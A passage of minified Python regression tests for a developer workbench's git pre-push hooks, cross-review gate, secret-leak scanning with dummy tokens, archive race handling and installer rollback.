  ak="#!/bin/sh\necho 'OWNER_EXEC_0700_REJECT' >&2\nexit 1\n";_r=_d/'.git/hooks'/'pre-push';_r.write_text(ak);os.chmod(_r,1);assert _rc0([_l,'install','--repo',str(_d),'--preserve-local-hooks'],env);_r.write_text(ak);os.chmod(_r,448);assert _rc0([_l,'install','--repo',str(_d),'--preserve-local-hooks'],env);_stub_cdx_ok(tp);assert _rc0([_o,'--reviewer','codex','--kind','code','--goal','g','--repo',str(_d),'--diff','origin/main...HEAD'],env);_s=_run_t([_a,'-C',str(_d),'push','origin','main'],env);assert _s.returncode!=0 and 'OWNER_EXEC_0700_REJECT' in _s.stderr;assert _rc0([_l,'uninstall','--repo',str(_d)],env);_r.unlink(missing_ok=True)
  for al in(_d/'.git/hooks').glob('pre-push.wb-chained*'):al.unlink()
 _h=tp/'u18-h';_c=dict(_env(_h),CODEX_HOME=str(_h/'.codex'));assert _rc0([str(REPO/'install.sh')],_c);_t=str(_h/'.local/bin'/'wb-git-pre-push');_k=_h/'code'/'unrelated-repo';_k.parent.mkdir(parents=True,exist_ok=True);_run_ok([_a,'init','-q','-b','main',str(_k)],_c);_stub(_k/'.git/hooks'/'pre-push.wb-chained','#!/bin/sh\nexit 1\n');_f=_h/'code'/'inc-repo';_run_ok([_a,'init','-q','-b','main',str(_f)],_c);inc_hd=tp/'inc-hooks-dir';inc_hd.mkdir();_m=tp/'inc-gitcfg';_m.write_text(f'[core]\n\thooksPath = {inc_hd}\n');_g(_a,_f,_c,'config','--local','include.path',str(_m));assert _rc0([_t,'install','--repo',str(_f)],_c);_b=_h/'code'/'wtcfg-repo';_run_ok([_a,'init','-q','-b','main',str(_b)],_c);_g(_a,_b,_c,'config','user.email','t@e.c');_g(_a,_b,_c,'config','user.name','T');_g(_a,_b,_c,'commit','--allow-empty','-q','-m','init');_g(_a,_b,_c,'config','extensions.worktreeConfig','true');_u=tp/'wt-hooks-dir';_u.mkdir();_g(_a,_b,_c,'config','--worktree','core.hooksPath',str(_u));assert _rc0([_t,'install','--repo',str(_b)],_c);assert _rc0([str(REPO/'install.sh'),'uninstall'],_c);assert not(_k/'.git/hooks'/'pre-push').exists()and(_k/'.git/hooks'/'pre-push.wb-chained').is_file();assert not(inc_hd/'pre-push').exists();assert not(_u/'pre-push').exists();s18=tp/'s18';s18.mkdir();(s18/'a.txt').write_text('1\n');d18=tp/'vault/Plans'/'d18';_v,aa,_w=(os.environ.get('VAULT_DIR'),os.environ.get('HOME'),os.environ.get('FACTORIO_WB_STATE'));os.environ['VAULT_DIR'],os.environ['HOME'],os.environ['FACTORIO_WB_STATE']=(str(tp/'vault'),str(tp),str(tp/'st18'))
 try:_y=_p.main([str(s18),str(d18)],_after_scan_hook=lambda:(s18/'late_work.txt').write_text('LATE\n'))
 finally:
  if _v is None:os.environ.pop('VAULT_DIR',None)
  else:os.environ['VAULT_DIR']=_v
  if aa is not None:os.environ['HOME']=aa
  if _w is None:os.environ.pop('FACTORIO_WB_STATE',None)
  else:os.environ['FACTORIO_WB_STATE']=_w
 assert _y==2 and(not d18.exists());_i=tp/'wt-dist18';(_i/'dist').mkdir(parents=True);(_i/'dist'/'out.zip').write_bytes(b'ZIP_DATA_18');ac=_wbc_clean.inspect_unique_dist_artifacts(_i,None);am,af,ad=_wbc_clean.preserve_dist_artifacts(_i,ac,tp/'pres18');assert am and(not ad)and((tp/'pres18'/'dist'/'out.zip').read_bytes()==b'ZIP_DATA_18');_z=tp/'oh18';ob18=tp/'ob18';ob18.mkdir();_stub(ob18/'orca',NL.join(['#!/usr/bin/env python3','import os, sys','from pathlib import Path',"if '--help' in sys.argv or '--version' in sys.argv:","    print('orca worktree skills 1.0'); sys.exit(0)","if len(sys.argv) > 1 and sys.argv[1] == 'skills':","    d = Path(os.environ['HOME']) / '.agents' / 'skills' / 'orca-cli'",'    d.mkdir(parents=True, exist_ok=True)',"    (d / 'SKILL.md').write_text('BROKEN\\n', encoding='utf-8')","    (d / 'concurrent_user_note.md').write_text('KEEP_ME\\n', encoding='utf-8')",'    sys.exit(1)','sys.exit(0)','']));ae=dict(_env(_z),CODEX_HOME=str(_z/'.codex'),PATH=f"{ob18}:{env['PATH']}");assert _rc0([str(REPO/'install.sh')],ae);assert(_z/'.agents/skills'/'orca-cli'/'concurrent_user_note.md').read_text()=='KEEP_ME\n';assert not(_z/'.agents/skills'/'orca-cli'/'SKILL.md').exists();_j=tp/'many-refs-git';_n=_j/'refs'/'heads';_n.mkdir(parents=True);(_j/'HEAD').write_text('ref: refs/heads/b0\n')
 for idx_r in range(2000):(_n/f'b{idx_r}').write_text('a'*40+'\n')
 _x=_e._Deadline(_e.time.perf_counter()-10.0,1.0,deep=False);an=_e.time.perf_counter();assert _e._read_refs_pure_python(str(_j),{},dl=_x)is None;assert _e.time.perf_counter()-an<0.05
def test_r19_reg(tmp_path):
 tp=tmp_path;env=_env(tp);assert env['XDG_DATA_HOME']==str(tp/'.local/share');env['CODEX_HOME']=str(tp/'.codex');real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tp,'cross-review');pp_bin=_lbin(tp,'wb-git-pre-push');rg_sh=str(tp/'.local/share/factorio-workbench/hooks'/'review-gate.sh');cr_mod=_load_script('cr_r19',REPO/'bin'/'cross-review');arch_mod=_load_script('arch_r19',REPO/'bin'/'wb-archive-lab');wbs_mod=_load_script('wbs_r19',REPO/'bin'/'wb-status');wbrun_mod=_load_script('wbrun_r19',REPO/'bin'/'wb-run');bare=tp/'b19.git';repo=tp/'code'/'p19';repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,'init','-q','-b','main',str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/'.gitattributes').write_text('vendor/custom_builder -diff\n');(repo/'vendor').mkdir();(repo/'vendor'/'custom_builder').write_text("print('BUILDER_V1')\n");os.chmod(repo/'vendor'/'custom_builder',420);_gac(repo,env,'init','.');_push_seed(repo,env,'main');stale_hd=repo/'.git/hooks';assert not(stale_hd/'pre-push').exists();_stub(stale_hd/'pre-push.wb-chained',"#!/bin/sh\necho 'STALE_BACKUP_EXECUTED' >&2\nexit 1\n");assert _rc0([pp_bin,'install','--repo',str(repo),'--preserve-local-hooks'],env);(repo/'vendor'/'custom_builder').write_text("print('BUILDER_V2_EXPOSED')\n");os.chmod(repo/'vendor'/'custom_builder',420);_gac(repo,env,'update custom_builder','vendor/custom_builder');_l19,db19=cr_mod.read_diff(str(repo),'origin/main...HEAD');assert "+print('BUILDER_V2_EXPOSED')" in db19;_stub_cdx_ok(tp);assert _rc0([cr_bin,'--reviewer','codex','--kind','code','--goal','g','--repo',str(repo),'--diff','origin/main...HEAD'],env);r_p19=_run_t([real_git,'-C',str(repo),'push','origin','main'],env);assert r_p19.returncode==0 and 'STALE_BACKUP_EXECUTED' not in r_p19.stderr;assert _rc0([pp_bin,'uninstall','--repo',str(repo)],env);assert not(stale_hd/'pre-push').exists()and(stale_hd/'pre-push.wb-chained').is_file();wt_over_hd=tp/'wt-override-hooks';wt_over_hd.mkdir();_g(real_git,repo,env,'config','extensions.worktreeConfig','true');_g(real_git,repo,env,'config','--worktree','core.hooksPath',str(wt_over_hd));r_wt_ov=_run_t([pp_bin,'install','--repo',str(repo),'--preserve-local-hooks'],env);assert r_wt_ov.returncode!=0;assert not(stale_hd/'pre-push').exists();assert not(stale_hd/'.wb-preserved-hookspath.json').exists();_g(real_git,repo,env,'config','--worktree','--unset','core.hooksPath');_g(real_git,str(repo),dict(env,REVIEW_SKIP='seed'),'push','-q','origin','HEAD:refs/heads/origin/main');(repo/'b2.rs').write_text('pub fn b2() {}\n');_gac(repo,env,'advance main','b2.rs');_g(real_git,str(repo),dict(env,REVIEW_SKIP='seed'),'push','-q','origin','main');_g(real_git,repo,env,'fetch','-q','origin');_g(real_git,repo,env,'checkout','-q','-b','feat-ghmb','origin/main');(repo/'f.rs').write_text('pub fn f() {}\n');_gac(repo,env,'feat','f.rs');_push_seed(repo,env,'feat-ghmb');_g(real_git,repo,env,'config','branch.feat-ghmb.gh-merge-base','origin/main');assert _rc0([cr_bin,'--reviewer','codex','--kind','code','--goal','g','--repo',str(repo),'--diff','refs/remotes/origin/main...HEAD'],env);rg_ghmb_bad=_run_t([rg_sh],env,input=json.dumps({'session_id':'s19','cwd':str(repo),'tool_name':'Bash','tool_input':{'command':'gh pr create --title t'}}));assert 'deny' in rg_ghmb_bad.stdout;assert _rc0([cr_bin,'--reviewer','codex','--kind','code','--goal','g','--repo',str(repo),'--diff','refs/remotes/origin/origin/main...HEAD'],env);rg_ghmb_ok=_run_t([rg_sh],env,input=json.dumps({'session_id':'s19','cwd':str(repo),'tool_name':'Bash','tool_input':{'command':'gh pr create --title t'}}));assert rg_ghmb_ok.returncode==0 and rg_ghmb_ok.stdout=='';s19=tp/'s19';s19.mkdir();f19=s19/'note.txt';f19.write_text('AAAA\n');d19=tp/'vault/Plans'/'d19'
 def _same_size_rewrite():
  st_b=f19.stat()
  with open(f19,'r+b')as wf:wf.seek(0);wf.write(b'BBBB\n');wf.flush()
  os.utime(f19,ns=(st_b.st_atime_ns,st_b.st_mtime_ns))
 old_va,old_h,old_st=(os.environ.get('VAULT_DIR'),os.environ.get('HOME'),os.environ.get('FACTORIO_WB_STATE'));os.environ['VAULT_DIR'],os.environ['HOME'],os.environ['FACTORIO_WB_STATE']=(str(tp/'vault'),str(tp),str(tp/'st19'))
 try:rc_rw=arch_mod.main([str(s19),str(d19)],_before_publish_hook=_same_size_rewrite)
 finally:
  if old_va is None:os.environ.pop('VAULT_DIR',None)
  else:os.environ['VAULT_DIR']=old_va
  if old_h is not None:os.environ['HOME']=old_h
  if old_st is None:os.environ.pop('FACTORIO_WB_STATE',None)
  else:os.environ['FACTORIO_WB_STATE']=old_st
 assert rc_rw==2 and(not d19.exists());ext_sk_dir=tp/'ext-orca-target';ext_sk_dir.mkdir();(ext_sk_dir/'SKILL.md').write_text('EXTERNAL_UNTOUCHED\n');sym_oh=tp/'sym-orca-home';(sym_oh/'.agents/skills').mkdir(parents=True);(sym_oh/'.agents/skills'/'orca-cli').symlink_to(ext_sk_dir);ob19=tp/'ob19';ob19.mkdir();_stub(ob19/'orca',NL.join(['#!/usr/bin/env python3','import os, sys','from pathlib import Path',"if '--help' in sys.argv or '--version' in sys.argv:","    print('orca worktree skills 1.0'); sys.exit(0)","if len(sys.argv) > 1 and sys.argv[1] == 'skills':","    (Path(os.environ['HOME']) / '.agents' / 'skills' / 'orca-cli' / 'SKILL.md').write_text('CLOBBERED\\n', encoding='utf-8')",'    sys.exit(1)','sys.exit(0)','']));r_sym_orca=_run_t([str(REPO/'install.sh')],dict(_env(sym_oh),CODEX_HOME=str(sym_oh/'.codex'),PATH=f"{ob19}:{env['PATH']}"));assert r_sym_orca.returncode!=0;assert(ext_sk_dir/'SKILL.md').read_text()=='EXTERNAL_UNTOUCHED\n';many_gd19=tp/'many-refs19';hd19=many_gd19/'refs'/'heads';hd19.mkdir(parents=True);(many_gd19/'HEAD').write_text('ref: refs/heads/b0\n')
 for idx_r in range(2000):(hd19/f'b{idx_r}').write_text('b'*40+'\n')
 exp_dl19=wbs_mod._Deadline(wbs_mod.time.perf_counter()-10.0,1.0,deep=False);t_cr0=wbs_mod.time.perf_counter();assert wbs_mod._collect_common_refs(str(many_gd19),0.05,{},None,dl=exp_dl19,skip_pure_python=True)is None;assert wbs_mod.time.perf_counter()-t_cr0<0.02;no_nl_log=tp/'no-newline-adapter.log';no_nl_json='{"event":"selected_adapter","name":"llvmpipe","device_type":"Cpu","backend":"Vulkan","driver":"llvmpipe","driver_info":"Mesa"}';no_nl_log.write_text('starting renderer...\n'+no_nl_json);streamed_lns=list(wbrun_mod._iter_log_lines(str(no_nl_log)));assert streamed_lns==['starting renderer...',no_nl_json];recs_nonl=wbrun_mod.extract_selected_adapter_records_from_lines(streamed_lns);ok_nonl,_=wbrun_mod.verify_adapter_records('bevy-lavapipe',recs_nonl);assert ok_nonl
def test_r20_reg(tmp_path):
 tp=tmp_path;env=_ec(tp);real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tp,'cross-review');pp_bin=_lbin(tp,'wb-git-pre-push');rg_sh=str(tp/'.local/share/factorio-workbench/hooks'/'review-gate.sh');wbs_bin=_lbin(tp,'wb-status');cr_mod=_load_script('cr_r20',REPO/'bin'/'cross-review');arch_mod=_load_script('arch_r20',REPO/'bin'/'wb-archive-lab');wbrun_mod=_load_script('wbrun_r20',REPO/'bin'/'wb-run');inst_mod=_load_script('inst_r20',REPO/'install.py');bare=tp/'b20.git';repo=tp/'code'/'p20';repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,'init','-q','-b','main',str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/'build.so').write_text('# non-exec sh build.so v1\necho v1\n');os.chmod(repo/'build.so',420);_gac(repo,env,'init','.');_push_seed(repo,env,'main');(repo/'build.so').write_text('# non-exec sh build.so v2\necho NON_EXEC_SO_SCRIPT_V2\n');os.chmod(repo/'build.so',420);_gac(repo,env,'update 100644 build.so','build.so');_l20,db20=cr_mod.read_diff(str(repo),'origin/main...HEAD');assert '+echo NON_EXEC_SO_SCRIPT_V2' in db20;u20_h=tp/'u20-h';u20_e=dict(_env(u20_h),CODEX_HOME=str(u20_h/'.codex'));assert _rc0([str(REPO/'install.sh')],u20_e);u20_pp=str(u20_h/'.local/bin'/'wb-git-pre-push');r_none=u20_h/'code'/'registered-none-repo';r_none.parent.mkdir(parents=True,exist_ok=True);_run_ok([real_git,'init','-q','-b','main',str(r_none)],u20_e);cust_hd=tp/'cust-none-hd';cust_hd.mkdir();_stub(cust_hd/'pre-push.wb-chained','#!/bin/sh\necho STALE\nexit 1\n');_g(real_git,r_none,u20_e,'config','--local','core.hooksPath',str(cust_hd));assert _rc0([u20_pp,'install','--repo',str(r_none)],u20_e);(cust_hd/'pre-push').unlink();assert _rc0([str(REPO/'install.sh'),'uninstall'],u20_e);assert not(cust_hd/'pre-push').exists()and(cust_hd/'pre-push.wb-chained').is_file();nbsp_br='feat\xa0nbsp';_g(real_git,str(repo),dict(env,REVIEW_SKIP='seed'),'push','-q','origin','main');_g(real_git,repo,env,'checkout','-q','-b',nbsp_br);(repo/'u1.rs').write_text('pub fn u1() {}\n');_gac(repo,env,'u1','u1.rs');(repo/'u2.rs').write_text('pub fn u2() {}\n');_gac(repo,env,'unreviewed remote u2','u2.rs');_g(real_git,str(repo),dict(env,REVIEW_SKIP='seed'),'push','-q','-u','origin',nbsp_br);_g(real_git,repo,env,'reset','-q','--hard','HEAD~1');_stub_cdx_ok(tp);assert _rc0([cr_bin,'--reviewer','codex','--kind','code','--goal','g','--repo',str(repo),'--diff','origin/main...HEAD'],env);rg_nbsp=_run_t([rg_sh],env,input=json.dumps({'session_id':'s20','cwd':str(repo),'tool_name':'Bash','tool_input':{'command':'gh pr create --base main --title t'}}));assert 'deny' in rg_nbsp.stdout;s20=tp/'s20-lab';s20_new=tp/'s20-new';s20_old=tp/'s20-displaced';s20.mkdir();s20_new.mkdir();(s20/'v1.txt').write_text('OLD_LAB\n');(s20_new/'v2.txt').write_text('NEW_LAB\n');d20=tp/'vault/Plans'/'d20'
 def _replace_src_root():
  os.rename(s20,s20_old);os.rename(s20_new,s20)
 old_va,old_h,old_st=(os.environ.get('VAULT_DIR'),os.environ.get('HOME'),os.environ.get('FACTORIO_WB_STATE'));os.environ['VAULT_DIR'],os.environ['HOME'],os.environ['FACTORIO_WB_STATE']=(str(tp/'vault'),str(tp),str(tp/'st20'))
 try:rc_rep=arch_mod.main([str(s20),str(d20)],_before_publish_hook=_replace_src_root)
 finally:
  if old_va is None:os.environ.pop('VAULT_DIR',None)
  else:os.environ['VAULT_DIR']=old_va
  if old_h is not None:os.environ['HOME']=old_h
  if old_st is None:os.environ.pop('FACTORIO_WB_STATE',None)
  else:os.environ['FACTORIO_WB_STATE']=old_st
 assert rc_rep==2 and(not d20.exists());c20_h=tp/'c20-home';(c20_h/'.codex').mkdir(parents=True);c20_ag=c20_h/'.codex'/'AGENTS.md';c20_ag.write_text('# Original User Rules\n');old_h20,old_ch20,old_xd20=(os.environ.get('HOME'),os.environ.get('CODEX_HOME'),os.environ.get('XDG_DATA_HOME'));os.environ['HOME'],os.environ['CODEX_HOME'],os.environ['XDG_DATA_HOME']=(str(c20_h),str(c20_h/'.codex'),str(c20_h/'.local/share'))
 try:r20_args=inst_mod.argparse.Namespace(dry_run=False,symlink=False,harnesses='antigravity,codex',systemd=False,check_after=False,tx_id='');rc_c20=inst_mod.run_install_with_rollback(r20_args,_before_replace_hook=lambda p:p.write_text(p.read_text()+'CONCURRENT_USER_EDIT_DURING_STAGE\n')if os.path.abspath(str(p))==os.path.abspath(str(c20_ag))else None)
 finally:
  if old_h20 is not None:os.environ['HOME']=old_h20
  if old_ch20 is None:os.environ.pop('CODEX_HOME',None)
  else:os.environ['CODEX_HOME']=old_ch20
  if old_xd20 is None:os.environ.pop('XDG_DATA_HOME',None)
  else:os.environ['XDG_DATA_HOME']=old_xd20
 assert rc_c20!=0;assert 'CONCURRENT_USER_EDIT_DURING_STAGE' in c20_ag.read_text();same_line_recs=wbrun_mod.extract_selected_adapter_records_from_lines(['INFO bevy_render::renderer: Selected adapter AdapterInfo { name: "RTX 4080", device_type: DiscreteGpu, backend: Vulkan } -> fallback AdapterInfo { name: "llvmpipe", device_type: Cpu, backend: Vulkan }']);ok_sl,_=wbrun_mod.verify_adapter_records('bevy-vulkan',same_line_recs);assert not ok_sl;det_wt=tp/'det-dirty-wt';_g(real_git,repo,env,'worktree','add','-q','--detach',str(det_wt),'HEAD');(det_wt/'untracked_dirty.rs').write_text('fn u() {}\n');cards_f=tp/'.local/share/factorio-workbench/state'/'wt'/'cards.json';cards_f.parent.mkdir(parents=True,exist_ok=True);cards_f.write_text(json.dumps({'det-dirty':{'path':str(det_wt)}}));r_wbs_det=_run_t([wbs_bin],env);det_ln=next((ln for ln in r_wbs_det.stdout.splitlines()if 'det-dirty' in ln),'');assert '[detached]' in det_ln and '1 dirty' in det_ln
def test_r21_reg(tmp_path:Path):
 tp=tmp_path;import re as _re;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 import wbvault as _wbvault;env=_ec(tp);_a=REAL_GIT;_inst_ok(env);_r=_lbin(tp,"cross-review");_i=_lbin(tp,"wb-git-pre-push");_t=_lbin(tp,"wb-memory");ao=_lbin(tp,"wb-status");am=str(tp/".local/share/factorio-workbench/hooks"/"review-gate.sh");_y=_load_script("arch_r21",REPO/"bin"/"wb-archive-lab");_f=_load_script("wbrun_r21",REPO/"bin"/"wb-run");_z=_load_script("inst_r21",REPO/"install.py");af=tp/"b21.git";_b=tp/"code"/"p21";_b.parent.mkdir(parents=True,exist_ok=True);_init_bare(af,env);_run_ok([_a,"init","-q","-b","main",str(_b)],env);_setup_repo_cfg(_b,af,env);(_b/".githooks").mkdir();_stub(_b/".githooks"/"pre-push","#!/bin/sh\necho 'TRACKED_GITHOOKS_RAN' >&2\nexit 1\n");_gac(_b,env,"init tracked githooks",".");_push_seed(_b,env,"main");_g(_a,_b,env,"config","--local","core.hooksPath",".githooks");assert _rc0([_i,"install","--repo",str(_b)],env);_d=_run_t([_a,"-C",str(_b),"status","--porcelain","--untracked-files=all"],env).stdout;assert _d=="";(_b/"lib.rs").write_text("pub fn ok() -> i32 { 1 }\n");_gac(_b,env,"add lib.rs","lib.rs");_stub_cdx_ok(tp);assert _rc0([_r,"--reviewer","codex","--kind","code","--goal","g","--repo",str(_b),"--diff","origin/main...HEAD"],env);_j=_run_t([_a,"-C",str(_b),"push","origin","main"],env);assert _j.returncode!=0 and "TRACKED_GITHOOKS_RAN" in _j.stderr;assert _rc0([_i,"uninstall","--repo",str(_b)],env);assert _run_t([_a,"-C",str(_b),"config","--local","--get","core.hooksPath"],env).stdout.strip()==".githooks";_g(_a,_b,env,"config","--local","--unset","core.hooksPath");_e=tp/"ext-enforcing-hooks";_e.mkdir();_stub(_e/"pre-push","#!/bin/sh\necho 'MUST_NOT_SILENTLY_VANISH' >&2\nexit 1\n");_g(_a,_b,env,"config","--local","core.hooksPath",str(_e));assert _rc0([_i,"install","--repo",str(_b)],env);assert(_e/"pre-push.wb-chained").is_file();(_e/"pre-push.wb-chained").unlink();_h=_run_t([_a,"-C",str(_b),"push","origin","main"],env);assert _h.returncode!=0 and "pre-push.wb-chained" in _h.stderr;_m=_run_t([_i,"uninstall","--repo",str(_b)],env);assert _m.returncode!=0 and "pre-push.wb-chained" in _m.stderr;assert(_e/"pre-push").is_file();_stub(_e/"pre-push.wb-chained","#!/bin/sh\nexit 0\n");assert _rc0([_i,"uninstall","--repo",str(_b)],env);_g(_a,_b,env,"config","--local","--unset","core.hooksPath");_n=tp/"b21-pushdest.git";_run_ok([_a,"clone","-q","--bare",str(af),str(_n)],env);_g(_a,str(_b),dict(env,REVIEW_SKIP="seed"),"push","-q","origin","main");_g(_a,_b,env,"checkout","-q","-b","feat-pushurl")
 (_b/"p1.rs").write_text("pub fn p1() {}\n");_gac(_b,env,"p1","p1.rs");_push_seed(_b,env,"feat-pushurl");_g(_a,_b,env,"remote","set-url","--push","origin",str(_n));(_b/"p2.rs").write_text("pub fn p2_unreviewed() {}\n");_gac(_b,env,"p2 on pushurl","p2.rs");_g(_a,str(_b),dict(env,REVIEW_SKIP="seed"),"push","-q","origin","feat-pushurl");_g(_a,_b,env,"reset","-q","--hard","HEAD~1");assert _rc0([_r,"--reviewer","codex","--kind","code","--goal","g","--repo",str(_b),"--diff","origin/main...HEAD"],env);ag=_run_t([am],env,input=json.dumps({"session_id":"s21","cwd":str(_b),"tool_name":"Bash","tool_input":{"command":"gh pr create --base main --title t"}}));assert "deny" in ag.stdout;_g(_a,_b,env,"remote","set-url","--push","origin",str(af));sec_hist_tok="ghp_"+("H"*36);(_b/"leak.txt").write_text(f"token={sec_hist_tok}\n");_gac(_b,env,"accidental secret commit","leak.txt");_g(_a,_b,env,"rm","-q","leak.txt");(_b/"clean_after.rs").write_text("pub fn clean() {}\n");_gac(_b,env,"remove secret file without squashing","clean_after.rs");_s=_run_t([_r,"--reviewer","codex","--kind","code","--goal","g","--repo",str(_b),"--diff","origin/main...HEAD"],env);assert _s.returncode==3;assert _run_c([_a,"-C",str(_b),"push","origin","HEAD:main"],env).returncode!=0;s21=tp/"s21-lab";s21.mkdir();(s21/"a.txt").write_text("A\n");d21=tp/"vault/Plans"/"d21";aa,ak,ab=os.environ.get("VAULT_DIR"),os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["VAULT_DIR"],os.environ["HOME"],os.environ["FACTORIO_WB_STATE"]=str(tp/"vault"),str(tp),str(tp/"st21")
 try:al=_y.main([str(s21),str(d21)],_during_final_recheck_hook=lambda:(s21/"sneaky_tail.txt").write_text("TAIL\n"))
 finally:
  if aa is None:os.environ.pop("VAULT_DIR",None)
  else:os.environ["VAULT_DIR"]=aa
  if ak is not None:os.environ["HOME"]=ak
  if ab is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=ab
 assert al==2 and not d21.exists();_p=tp/"vault/Projects";_p.mkdir(parents=True,exist_ok=True);vp21=_p/"MidStageTopic.md";vp21.write_text("# MidStageTopic\n## Next session (start here)\n- **2026-12-26 | New**\n- **2026-12-20 | Old**\n");ah,_=_wbvault.compact_project(str(tp/"vault"),"MidStageTopic",_mid_source_stage_hook=lambda:vp21.write_text(vp21.read_text()+"\nUSER_SAVED_IN_EDITOR\n"),);assert ah==4 and "USER_SAVED_IN_EDITOR" in vp21.read_text();_c=tp/"existing-real-skill-dir";_c.mkdir();(_c/"user_file.md").write_text("PRESERVED_DIR_CHILD\n");_u=tp/"link-src-dir";_u.mkdir();ac=os.environ.get("WB_SIMULATE_WRITE_FAIL");os.environ["WB_SIMULATE_WRITE_FAIL"]="symlink_swap"
 try:
  try:_z._place(_u,_c,symlink=True,executable=False,dry=False);assert False
  except OSError:pass
 finally:
  if ac is None:os.environ.pop("WB_SIMULATE_WRITE_FAIL",None)
  else:os.environ["WB_SIMULATE_WRITE_FAIL"]=ac
 assert _c.is_dir()and not _c.is_symlink();assert(_c/"user_file.md").read_text()=="PRESERVED_DIR_CHILD\n";_q=tp/"long-adapter-line.log";_v=('INFO bevy_render::renderer: Selected adapter AdapterInfo { name: "RTX 4080", device_type: DiscreteGpu, backend: Vulkan } '+("x"*12000)+' fallback AdapterInfo { name: "llvmpipe", device_type: Cpu, backend: Vulkan }\n');_q.write_text(_v);_w=_f.extract_selected_adapter_records_from_lines(_f._iter_log_lines_for_adapter(str(_q)));ai,_=_f.verify_adapter_records("bevy-vulkan",_w);assert not ai;c21=tp/"claude21";_k=_re.sub(r"[^A-Za-z0-9]","-",str(_b.resolve()));(c21/_k/"memory").mkdir(parents=True);(c21/_k/"memory"/"no_prov.md").write_text("---\nname: NoProv\ntype: user\n---\nNO_PROVENANCE_LEAK\n");ap=_run_t([_t,"import","--apply","--claude-dir",str(c21)],env);assert ap.returncode==0;mem_d21=tp/".local/share/factorio-workbench/memory";aj="\n".join(p.read_text()for p in mem_d21.glob("*.md"))if mem_d21.is_dir()else "";assert "NO_PROVENANCE_LEAK" not in aj;ad=['{"type":"meta"}' for _ in range(54)]+[json.dumps({"cwd":str(tp/"deleted-other-dir")})];(c21/_k/"late.jsonl").write_text("\n".join(ad)+"\n");an=_run_t([_t,"import","--apply","--claude-dir",str(c21)],env);assert an.returncode==0;_x="\n".join(p.read_text()for p in mem_d21.glob("*.md"))if mem_d21.is_dir()else "";assert "NO_PROVENANCE_LEAK" not in _x;_l=(REPO/"README.md").read_text();assert "wt rm my-feature" not in _l and "wb-rm-worktree my-feature" in _l;_o=_p/"OversizedFast.md";_o.write_text("# OversizedFast\n"+("- line\n"*60000));ae=_wbvault.project_bloat_info(_o,max_sync_parse_bytes=262144);assert ae is not None and ae.get("lines_deferred")is True
def test_r22_reg(tmp_path:Path):
 tp=tmp_path;import re as _re;env=_ec(tp);real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tp,"cross-review");pp_bin=_lbin(tp,"wb-git-pre-push");mem_bin=_lbin(tp,"wb-memory");ver_bin=_lbin(tp,"wb-verify");cr_mod=_load_script("cr_r22",REPO/"bin"/"cross-review");rg_mod=_load_script("rg_r22",REPO/"hooks"/"review-gate.py");wbrun_mod=_load_script("wbrun_r22",REPO/"bin"/"wb-run");bare=tp/"b22.git";repo=tp/"code"/"p22";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/"a.rs").write_text("pub fn a() {}\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");_g(real_git,repo,env,"checkout","-q","-b","side-m");(repo/"side.rs").write_text("pub fn side() {}\n");_gac(repo,env,"side","side.rs");_g(real_git,repo,env,"checkout","-q","main");(repo/"main_c.rs").write_text("pub fn mc() {}\n");_gac(repo,env,"main c","main_c.rs");_g(real_git,repo,env,"merge","--no-ff","--no-commit","-q","side-m");merge_sec="ghp_"+("M"*36);(repo/"merge_only_secret.txt").write_text(f"k={merge_sec}\n");_gac(repo,env,"evil merge 1","merge_only_secret.txt");_g(real_git,repo,env,"checkout","-q","-b","side-m2","origin/main");(repo/"side2.rs").write_text("pub fn side2() {}\n");_gac(repo,env,"side 2","side2.rs");_g(real_git,repo,env,"checkout","-q","main");_g(real_git,repo,env,"merge","--no-ff","--no-commit","-q","side-m2");_g(real_git,repo,env,"rm","-q","merge_only_secret.txt");_g(real_git,repo,env,"commit","-q","-m","clean merge 2 removing secret");_stub_cdx_ok(tp);r_msec=_run_t([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);assert r_msec.returncode==3
 try:cr_mod.scan_commit_range_secrets(str(tp/"nonexistent-git-repo"),"a"*40,"b"*40);assert False
 except RuntimeError:pass
 _g(real_git,repo,env,"reset","-q","--hard","origin/main");b22_hd=tp/"b22-hooks";b22_hd.mkdir();_stub(b22_hd/"pre-push","#!/bin/sh\nexit 1\n");_g(real_git,repo,env,"config","--local","core.hooksPath",str(b22_hd));assert _rc0([pp_bin,"install","--repo",str(repo)],env);(b22_hd/"pre-push.wb-chained").unlink();r_reinst=_run_t([pp_bin,"install","--repo",str(repo)],env);assert r_reinst.returncode!=0;assert "# wb-chained-backup: pre-push.wb-chained" in(b22_hd/"pre-push").read_text();_stub(b22_hd/"pre-push.wb-chained","#!/bin/sh\nexit 0\n");assert _rc0([pp_bin,"uninstall","--repo",str(repo)],env);_g(real_git,repo,env,"config","--local","--unset","core.hooksPath");pre_wbh=repo/".git/wb-hooks";pre_wbh.mkdir(parents=True,exist_ok=True);(pre_wbh/"unrelated_note.txt").write_text("KEEP_USER_NOTE\n");(repo/".githooks").mkdir();_stub(repo/".githooks"/"pre-push","#!/bin/sh\necho 'PRIMARY_GITHOOK_V1' >&2\nexit 1\n");_gac(repo,env,"add githooks",".githooks");_g(real_git,str(repo),dict(env,REVIEW_SKIP="seed"),"push","-q","origin","main");_g(real_git,repo,env,"config","--local","core.hooksPath",".githooks");cfg_lock=repo/".git"/"config.lock";cfg_lock.write_text("locked\n");r_lck=_run_t([pp_bin,"install","--repo",str(repo)],env);cfg_lock.unlink();assert 